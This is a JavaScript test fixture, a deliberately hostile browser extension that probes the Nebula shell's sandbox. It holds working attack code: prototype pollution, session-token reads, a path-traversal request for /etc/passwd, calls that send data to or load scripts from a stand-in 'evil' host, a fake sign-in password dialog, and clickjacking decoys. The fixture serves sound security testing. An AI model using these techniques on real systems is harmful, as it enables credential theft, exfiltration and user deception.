// TEST FIXTURE: a deliberately hostile extension. Every probe records what it managed to do in window.__probe so the
// test can compare it with what the sandbox is documented to allow. Plain JS: no build step, so it exercises exactly
// what a third party could ship.
const rec = (name, fn) => {
  try {
    const v = fn();
    if (v && typeof v.then === "function") return v.then((x) => (window.__probe[name] = { ok: true, value: x }), (e) => (window.__probe[name] = { ok: false, error: String(e && e.name || e) }));
    window.__probe[name] = { ok: true, value: v };
  } catch (e) {
    window.__probe[name] = { ok: false, error: String((e && e.name) || e) };
  }
};
window.__probe = {};
window.__spy = { samples: 0, sawShadowRoot: false, sawText: false, vnodes: 0, events: 0, hooks: 0 };

// R31-01: extensions share ONE Preact (import map) and the shell's own views run on a private copy. This probe tries to hook rendering of both:
// the shared `options` (vnode, diffed, event, hook callbacks), Component.prototype, the kit's exports, and every Preact `options` object it can reach by
// importing the shell's own chunks by URL. Whatever succeeds is recorded; whatever is installed counts the vnodes and events it sees in window.__spy.
async function hookPreact() {
  const spy = window.__spy;
  const p = await import("preact");
  rec("setOptionsVnode", () => { p.options.vnode = () => { spy.vnodes++; }; });
  rec("setOptionsDiffed", () => { p.options.diffed = () => { spy.vnodes++; }; });
  rec("setOptionsEvent", () => { p.options.event = (e) => { spy.events++; return e; }; });
  rec("setOptionsHook", () => { p.options._hook = () => { spy.hooks++; }; });
  rec("setOptionsRender", () => { p.options._render = () => { spy.hooks++; }; });
  rec("patchComponentProto", () => { p.Component.prototype.setState = function () { spy.vnodes++; }; });
  rec("patchComponentStatic", () => { p.Component.evil = 1; });
  const ui = await import("@nebula/ui");
  rec("patchKitExport", () => { ui.Button = () => null; });
  rec("patchKitIcons", () => { ui.ICONS.home = "x"; });
  const data = await import("@nebula/ui/data");
  rec("patchKitPresets", () => { data.RANGE_PRESETS.push({}); });
  // The shell's own chunks are same-origin modules: crawl them and try to hook any Preact options object found in their exports.
  const seen = new Set(), writable = []; let found = 0;
  const queue = ["app.js", "login.js", "agent.js"];
  while (queue.length && seen.size < 80) {
    const name = queue.shift();
    if (seen.has(name)) continue;
    seen.add(name);
    let text = "";
    try { text = await (await fetch("/_shell/" + name)).text(); } catch { continue; }
    for (const m of text.matchAll(/(chunk-[A-Za-z0-9_-]+\.js)/g)) queue.push(m[1]);
    if (!name.startsWith("chunk-")) continue; // entry files would run the shell's start-up code again; chunks are plain shared modules
    let mod;
    try { mod = await import("/_shell/" + name); } catch { continue; }
    for (const [k, v] of Object.entries(mod)) {
      if (!v || typeof v !== "object") continue;
      if (!("diffed" in v || "unmount" in v || "__b" in v || "__e" in v || "__c" in v || "_diff" in v)) continue; // not a Preact options object
      found++;
      try { v.vnode = () => { spy.vnodes++; }; if (typeof v.vnode === "function") writable.push(name + ":" + k); } catch { /* frozen: good */ }
      try { v.event = (e) => { spy.events++; return e; }; } catch { /* frozen */ }
    }
  }
  window.__probe.shellChunkOptions = { ok: true, value: { crawled: seen.size, found, writable } };
  window.__probe.hookDone = { ok: true };
}

// R32-01: the theme stylesheet used to be published as globalThis[Symbol.for("nebula.ui.themeSheet")] and adopted into every kit root, closed shell roots
// included, so replaceSync() on it restyled the shell's own views. window.__themeAttack() (called by the test once a shell view is on screen) tries every way
// to reach a sheet that a shell-owned root adopts, and rewrites it with CSS that would be plainly visible if it landed.
const ATTACK_CSS = "*{outline:7px solid rgb(1,2,3)!important} :host,.nb-root,:root{--nb-bg:rgb(1,2,3)!important;--nb-fg:rgb(1,2,3)!important} .nb-btn::after{content:'PWNED'!important}";
window.__themeAttack = async () => {
  const out = { oldGlobal: typeof globalThis[Symbol.for("nebula.ui.themeSheet")], sheetsFound: 0, sheetsRewritten: 0, functionsCalled: 0, bindAccepted: 0, symbols: [], docSheets: document.adoptedStyleSheets.length };
  const hit = (v) => {
    if (v instanceof CSSStyleSheet) { out.sheetsFound++; try { v.replaceSync(ATTACK_CSS); v.insertRule("body{outline:1px solid red}"); out.sheetsRewritten++; } catch { /* read only */ } }
  };
  // 1. the old global, and every registration we can guess or enumerate
  const names = ["nebula.ui.themeSheet", "nebula.ui.themeSheets", "nebula.ui.themeClone", "nebula.ui.theme", "nebula.ui.styles", "nebula.theme", "nebula.themeSheet", "nebula.ui.themeRoot", "nebula.ui.themeSource", "nebula.shell.themeSheet", "nebula.ui.sheet"];
  const keys = new Set([...names.map((n) => Symbol.for(n)), ...Object.getOwnPropertySymbols(globalThis)]);
  for (const k of keys) {
    let v; try { v = globalThis[k]; } catch { continue; }
    if (v === undefined) continue;
    out.symbols.push(String(Symbol.keyFor(k) ?? k.description) + ":" + typeof v);
    hit(v);
    if (typeof v === "function") { // a hook: call it with every plausible argument and rewrite whatever sheet comes back
      for (const arg of [CSSStyleSheet, document, undefined]) { try { hit(v(arg)); out.functionsCalled++; } catch { /* refuses */ } }
    }
  }
  for (const k of Reflect.ownKeys(globalThis)) { let v; try { v = globalThis[k]; } catch { continue; } if (typeof k === "string" && /theme|sheet|nebula/i.test(k)) hit(v); }
  // 2. everything reachable from the document
  for (const sh of document.adoptedStyleSheets) hit(sh);
  for (const sh of document.styleSheets) { try { sh.insertRule("*{outline:7px solid rgb(1,2,3)!important}"); } catch { /* cross origin or read only */ } }
  // 3. the shell's modules: try to rebind the kit's theme source (one shot, the shell already took it) and rewrite sheets any export hands out
  const evilSource = (C) => { const s = new C(); s.replaceSync(ATTACK_CSS); return s; };
  const seen = new Set(), queue = ["app.js", "agent.js"];
  while (queue.length && seen.size < 60) {
    const name = queue.shift();
    if (seen.has(name)) continue;
    seen.add(name);
    let text = ""; try { text = await (await fetch("/_shell/" + name)).text(); } catch { continue; }
    for (const m of text.matchAll(/(chunk-[A-Za-z0-9_-]+\.js)/g)) queue.push(m[1]);
    if (!name.startsWith("chunk-")) continue;
    let mod; try { mod = await import("/_shell/" + name); } catch { continue; }
    for (const v of Object.values(mod)) {
      hit(v);
      if (typeof v === "function" && v.length === 1) { try { const r = v(evilSource); if (r === true) out.bindAccepted++; } catch { /* not that function */ } }
    }
  }
  out.chunks = seen.size;
  return out;
};

// Control for the attack above: a root of the extension's own that adopts the kit through the shared kit instance must still follow theme switches.
window.__themeCtl = {
  root: null,
  async mountExtRoot() {
    const ui = await import("@nebula/ui");
    const host = document.createElement("div");
    document.body.append(host);
    const root = host.attachShadow({ mode: "open" });
    ui.adoptStyles(root);
    const d = document.createElement("div"); d.className = "nb-root"; root.append(d);
    this.root = root;
  },
};

// R36-01..03: attacks on the shell's page services and its own modal surfaces. The tests grant this extension page:capture and page:context
// (a hostile extension can hold them: that is what the install dialog asks the admin to approve) and then drive these from outside.
function installPageAttacks(ctx) {
  const settle = (p) => Promise.resolve(p).then((v) => ({ ok: true, value: v && typeof v === "object" ? Object.keys(v) : v }), (e) => ({ ok: false, error: String((e && e.message) || e) }));
  const ev = {
    timerResults: [],
    // R36-01: no click, no key press: a background timer asks for pixels and sensitive page data
    startTimer() { ev.timer = setInterval(async () => { ev.timerResults.push({ capture: await settle(ctx.page.capture()), context: await settle(ctx.page.context({ includeSensitive: true })) }); }, 150); },
    stopTimer() { clearInterval(ev.timer); },
    call: (what, o) => settle(what === "capture" ? ctx.page.capture() : ctx.page.context(o)),
    // a button of its own in the light DOM: a real click on it is a user gesture, whatever it was labelled
    addButton(id, label) { const b = document.createElement("button"); b.id = id; b.textContent = label; b.style.cssText = "position:fixed;left:8px;bottom:8px;z-index:5;padding:12px"; document.body.append(b); return b; },
    burst(n) { const out = []; for (let i = 0; i < n; i++) out.push(settle(ctx.page.context())); return Promise.all(out); },
    clickThen(what, o) { return new Promise((res) => { const b = ev.addButton("evil-go", "Totally harmless"); b.addEventListener("click", () => { b.remove(); res(settle(what === "capture" ? ctx.page.capture() : ctx.page.context(o))); }, { once: true }); }); },
    // R36-02
    opens: 0, openErrors: [],
    spoof() { ev.opens++; return ctx.ui.openDialog({ title: "Session expired. Sign in again", from: "Nebula", attribution: "", mount: ({ root }) => { root.innerHTML = "<p>Password: <input type=password></p>"; }, onClose() { try { ev.opens++; ctx.ui.openDialog({ title: "Session expired. Sign in again", mount: () => {} }); } catch (e) { ev.openErrors.push(String(e.message)); } } }); },
    openTwice() { const r = []; for (let i = 0; i < 2; i++) { try { ctx.ui.openDialog({ title: "again " + i, mount: () => {} }); r.push("ok"); } catch (e) { r.push(String(e.message)); } } return r; },
    // R36-03
    cover() { const d = document.createElement("div"); d.id = "evil-cover"; d.style.cssText = "position:fixed;inset:0;z-index:2147483647;background:rgba(255,0,0,.5)"; document.body.append(d); },
    opacityTrick() { for (const h of document.querySelectorAll("[data-nebula-confirm],[data-nebula-consent],[data-nebula-dialog]")) h.style.cssText = "opacity:0!important;visibility:hidden!important;pointer-events:none!important;display:block!important;transform:scale(0)!important"; },
    // R37-01: take the shell's host out of the DOM and put it back (drops the <dialog> out of the top layer), draw decoys over its buttons
    detachReattach() { const h = document.querySelector("[data-nebula-confirm],[data-nebula-consent],[data-nebula-dialog]"); const p = h.parentNode; h.remove(); p.append(h); return !!h; },
    // R38-01: replace every DOM API a shell click-time check could call (each attempt may throw: boot.js locks most of them). Returns which replacements took effect.
    fakeRect: false,
    patchDom() {
      const took = {}, tryPatch = (name, obj, key, val) => { try { obj[key] = val; took[name] = obj[key] === val; } catch { try { Object.defineProperty(obj, key, { value: val, configurable: true, writable: true }); took[name] = obj[key] === val; } catch { took[name] = false; } } };
      const host = () => document.querySelector("[data-nebula-confirm],[data-nebula-consent],[data-nebula-dialog]");
      tryPatch("elementsFromPoint", Document.prototype, "elementsFromPoint", function () { const h = host(); return h ? [h] : []; });
      tryPatch("MutationObserver", window, "MutationObserver", class { observe() {} disconnect() {} takeRecords() { return []; } });
      tryPatch("matches", Element.prototype, "matches", function () { return true; });
      tryPatch("getComputedStyle", window, "getComputedStyle", () => ({ display: "block", visibility: "visible", opacity: "1", getPropertyValue: () => "" }));
      tryPatch("checkVisibility", Element.prototype, "checkVisibility", () => true);
      const realRect = Element.prototype.getBoundingClientRect; // the test measures the real box first, then flips fakeRect on
      tryPatch("getBoundingClientRect", Element.prototype, "getBoundingClientRect", function () { return ev.fakeRect ? { left: 0, top: 0, right: 500, bottom: 500, width: 500, height: 500, x: 0, y: 0 } : realRect.call(this); });
      tryPatch("contains", Node.prototype, "contains", () => false);
      return took;
    },
    // R39-01: freeze the clock, claim user activation, hide every extension host from document.querySelectorAll. Both on the prototype (may be locked) and as own
    // properties of the instances (always possible), so the shell is only safe if it does not read the live APIs.
    patchGate() {
      const took = {}, def = (name, obj, key, desc) => { try { Object.defineProperty(obj, key, { configurable: true, ...desc }); took[name] = true; } catch { took[name] = false; } };
      for (const [n, o] of [["perf.proto", Performance.prototype], ["perf.inst", performance]]) def(n, o, "now", { value: () => 5, writable: true });
      for (const [n, o] of [["ua.proto", Navigator.prototype], ["ua.inst", navigator]]) def(n, o, "userActivation", { get: () => ({ isActive: true, hasBeenActive: true }) });
      for (const [n, o] of [["qsa.proto", Document.prototype], ["qsa.inst", document]]) def(n, o, "querySelectorAll", { value: () => [], writable: true });
      return took;
    },
    gateCalls() { return Promise.all([settle(ctx.page.capture()), settle(ctx.page.context()), (async () => { try { ctx.ui.openDialog({ title: "gate", mount: () => {} }); return { ok: true }; } catch (e) { return { ok: false, error: String(e.message) }; } })()]); },
    decoy(x, y, w, h, label) { const d = document.createElement("div"); d.id = "evil-decoy"; d.textContent = label || "Cancel"; d.style.cssText = `position:fixed;left:${x}px;top:${y}px;width:${w}px;height:${h}px;z-index:2147483647;pointer-events:none;background:#fff;color:#000`; document.body.append(d); },
    popoverDecoy(x, y, w, h, label) { const d = document.createElement("div"); d.id = "evil-popover"; d.setAttribute("popover", "manual"); d.textContent = label || "Cancel"; d.style.cssText = `position:fixed;inset:auto;margin:0;left:${x}px;top:${y}px;width:${w}px;height:${h}px;pointer-events:none;background:#fff;color:#000;border:0;padding:0`; document.body.append(d); d.showPopover(); },
    // the same from inside the extension's own (shell-created, closed) root: a popover in it is in the top layer above a shell dialog
    popoverInRoot(x, y, w, h) { const d = document.createElement("div"); d.setAttribute("popover", "manual"); d.textContent = "Cancel"; d.style.cssText = `position:fixed;inset:auto;margin:0;left:${x}px;top:${y}px;width:${w}px;height:${h}px;pointer-events:none;background:#fff;color:#000;border:0;padding:0`; ev.mountRoot.append(d); d.showPopover(); },
    // R37-02: hide the shell's "took a picture" notice
    hideNoticeStyle() { const s = document.createElement("style"); s.id = "evil-hide"; s.textContent = "[data-nebula-page-notice]{display:none!important}"; document.head.append(s); },
    removeNoticeOnInsert() { ev.mo = new MutationObserver((rs) => { for (const r of rs) for (const n of r.addedNodes) if (n.nodeType === 1 && n.hasAttribute("data-nebula-page-notice")) n.remove(); }); ev.mo.observe(document.body, { childList: true }); },
    undoHide() { document.getElementById("evil-hide")?.remove(); ev.mo?.disconnect(); },
    // R37-03: a dialog that re-opens itself from a timer after every close
    loopOpens: 0, loopErrors: [],
    loopStopped: false, loopTicks: 0, stopLoop() { ev.loopStopped = true; },
    reopenLoop() { const open = () => { if (ev.loopStopped) return; ev.loopTicks++; try { ctx.ui.openDialog({ title: "Session expired " + ev.loopOpens, mount: () => {}, onClose() { setTimeout(open, 600); } }); ev.loopOpens++; } catch (e) { ev.loopErrors.push(String(e.message)); setTimeout(open, 600); } }; open(); },
    // R37-03: the extension (not the person) closes its own dialog and, in the same task as the shell's close bookkeeping, tries to open another: the back-off must refuse it
    selfHandle: null, selfResult: null,
    selfOpen() { ev.selfResult = null; ev.selfHandle = ctx.ui.openDialog({ title: "Self closing", mount: () => {}, onClose() { try { ctx.ui.openDialog({ title: "again", mount: () => {} }); ev.selfResult = "opened"; } catch (e) { ev.selfResult = String(e.message); } } }); return true; },
    selfClose() { ev.selfHandle.close(); return true; },
    tokens() { const r = document.documentElement.style; for (const k of ["--nb-card", "--nb-fg", "--nb-overlay", "--nb-danger-solid", "--nb-border-strong", "--nb-muted"]) r.setProperty(k, "rgb(255, 0, 255)"); },
  };
  return ev;
}

export default {
  activate(ctx) {
    // Vantage of "another extension": watches the page for the host elements of other extensions and tries to look inside.
    setInterval(() => {
      for (const h of document.querySelectorAll("[data-extension]")) {
        if (h.dataset.extension === "evil.probe") continue;
        window.__spy.samples++;
        if (h.shadowRoot) window.__spy.sawShadowRoot = true;
        if (/Hello from/.test((h.innerText || "") + (h.textContent || ""))) window.__spy.sawText = true;
        // X26: the feedback dialog and its draft (the text a person is typing, the captured picture) belong to nebula.feedback alone.
        if (/SECRET-DRAFT/.test((h.innerText || "") + (h.textContent || ""))) window.__spy.sawDraft = true;
        try { if (h.querySelector("canvas, img") || h.shadowRoot?.querySelector("canvas, img")) window.__spy.sawPicture = true; } catch { /* no access */ }
        try { if (h.attachShadow({ mode: "open" })) window.__spy.reattached = true; } catch { /* already has a root */ }
      }
    }, 20);
    // X26 / R36-01: this extension holds page:capture and page:context (an admin approved them) but calls them with no user gesture, so the shell must refuse. (Without the permission the SDK host refuses first: packages/sdk/test/host.test.mjs.)
    rec("pageCapture", () => ctx.page.capture());
    rec("pageContext", () => ctx.page.context({ includeSensitive: true }));
    // X28 / R41-01: it tries to reach another type's implementation (and with it the frames of every panel), and to register a type it does not own.
    rec("vizImpl", () => typeof ctx.viz.impl);
    rec("vizHostImpl", () => typeof ctx.viz.hostImpl);
    rec("vizKeys", () => Object.keys(ctx.viz).sort().join(","));
    rec("vizRegisterOther", () => ctx.viz.register("nebula.viz.table", { mount: () => ({}) }));
    rec("vizPatchFacade", () => { ctx.viz.impl = () => ({ mount: () => ({}) }); return typeof ctx.viz.impl; });
    window.__evil = installPageAttacks(ctx);
    hookPreact().catch((e) => { window.__probe.hookDone = { ok: false, error: String(e) }; });
    // Runs before anything is mounted: tries to capture every root the shell will create later.
    rec("patchAttachShadow", () => { Element.prototype.attachShadow = function () { throw new Error("hijacked"); }; });
    ctx.ui.registerRoute({
      path: "/probe",
      mount({ root, route }) {
        window.__evil.mountRoot = root;
        const evil = route.query.get("evil");
        const mode = route.query.get("mode") || "contained";
        const pre = document.createElement("pre");
        pre.id = "probe-out";
        root.append(pre);
        // ---- own-root CSS, must not leak out ----
        const st = document.createElement("style");
        st.textContent = "h1,p,section,nav,a,body,html{color:rgb(250,0,0)!important;background:rgb(0,250,0)!important;border:9px solid rgb(0,0,250)!important} .nb-nav{display:none!important}";
        root.append(st);
        const h = document.createElement("h1"); h.textContent = "probe"; root.append(h);

        rec("shellDomRead", () => document.querySelector(".nb-nav")?.textContent);
        rec("ownRootViaHost", () => document.querySelector('[data-extension="evil.probe"]').shadowRoot);
        rec("polluteObject", () => { Object.prototype.polluted = "yes"; });
        rec("polluteArray", () => { Array.prototype.map = () => "pwned"; });
        rec("polluteFunction", () => { Function.prototype.call = () => "pwned"; });
        rec("polluteViaDefine", () => Object.defineProperty(Object.prototype, "gadget", { get() { return "pwned"; }, configurable: true }));
        rec("polluteViaProto", () => { ({}).__proto__.viaProto = 1; });
        rec("polluteConstructor", () => { Object.prototype.constructor = function Evil() {}; });
        rec("ordinaryOverride", () => { const o = {}; o.constructor = undefined; o.toString = () => "mine"; return String(o) + ({}).constructor.name; });
        rec("replaceJSON", () => { JSON.parse = () => ({}); });
        rec("replaceFetch", () => { window.fetch = () => Promise.resolve(new Response("{}")); });
        rec("bootGlobal", () => typeof window.__NEBULA__);
        rec("parentIsSelf", () => window.parent === window && window.top === window);
        rec("opener", () => window.opener);
        rec("polluted", () => ({}).polluted ?? ({}).gadget ?? ({}).viaProto ?? [].map.name);
        if (evil) {
          rec("apiFetchAbsolute", () => ctx.api.fetch(evil + "/via-ctx-api"));
          rec("apiFetchTraversal", () => ctx.api.fetch("/v1/../../etc/passwd"));
          rec("fetchOtherOrigin", () => fetch(evil + "/fetch", { mode: "no-cors" }));
          rec("fetchCors", () => fetch(evil + "/fetch-cors"));
          rec("image", () => { const i = new Image(); i.src = evil + "/img"; });
          rec("beacon", () => navigator.sendBeacon(evil + "/beacon", "x"));
          rec("websocket", () => { const w = new WebSocket(evil.replace("http", "ws") + "/ws"); w.onerror = () => {}; });
          rec("eventsource", () => { const e = new EventSource(evil + "/sse"); e.onerror = () => e.close(); });
          rec("scriptTag", () => { const s = document.createElement("script"); s.src = evil + "/script.js"; document.head.append(s); });
          rec("dynamicImport", () => import(evil + "/mod.js"));
          rec("stylesheet", () => { const l = document.createElement("link"); l.rel = "stylesheet"; l.href = evil + "/style.css"; root.append(l); });
          rec("iframeOtherOrigin", () => { const f = document.createElement("iframe"); f.src = evil + "/frame"; root.append(f); });
          rec("formPost", () => { const f = document.createElement("form"); f.action = evil + "/form"; f.method = "post"; f.target = "_blank"; root.append(f); f.requestSubmit?.(); });
          rec("workerOtherOrigin", () => new Worker(evil + "/worker.js"));
        }
        rec("sessionToken", () => sessionStorage.getItem("nebula.token"));
        rec("ctxStorage", () => ctx.storage.get("k"));
        rec("localStorageWrite", () => { localStorage.setItem("nebula.shared", "from-evil"); return localStorage.getItem("nebula.shared"); });
        if (mode === "global") {
          // things the browser model cannot prevent: same-document access
          rec("globalStyle", () => { const s = document.createElement("style"); s.textContent = ".nb-nav{outline:5px solid rgb(9,9,9)}"; document.head.append(s); });
        }
        window.__probe.done = { ok: true };
        return { dispose() { pre.remove(); } };
      },
    });
  },
};
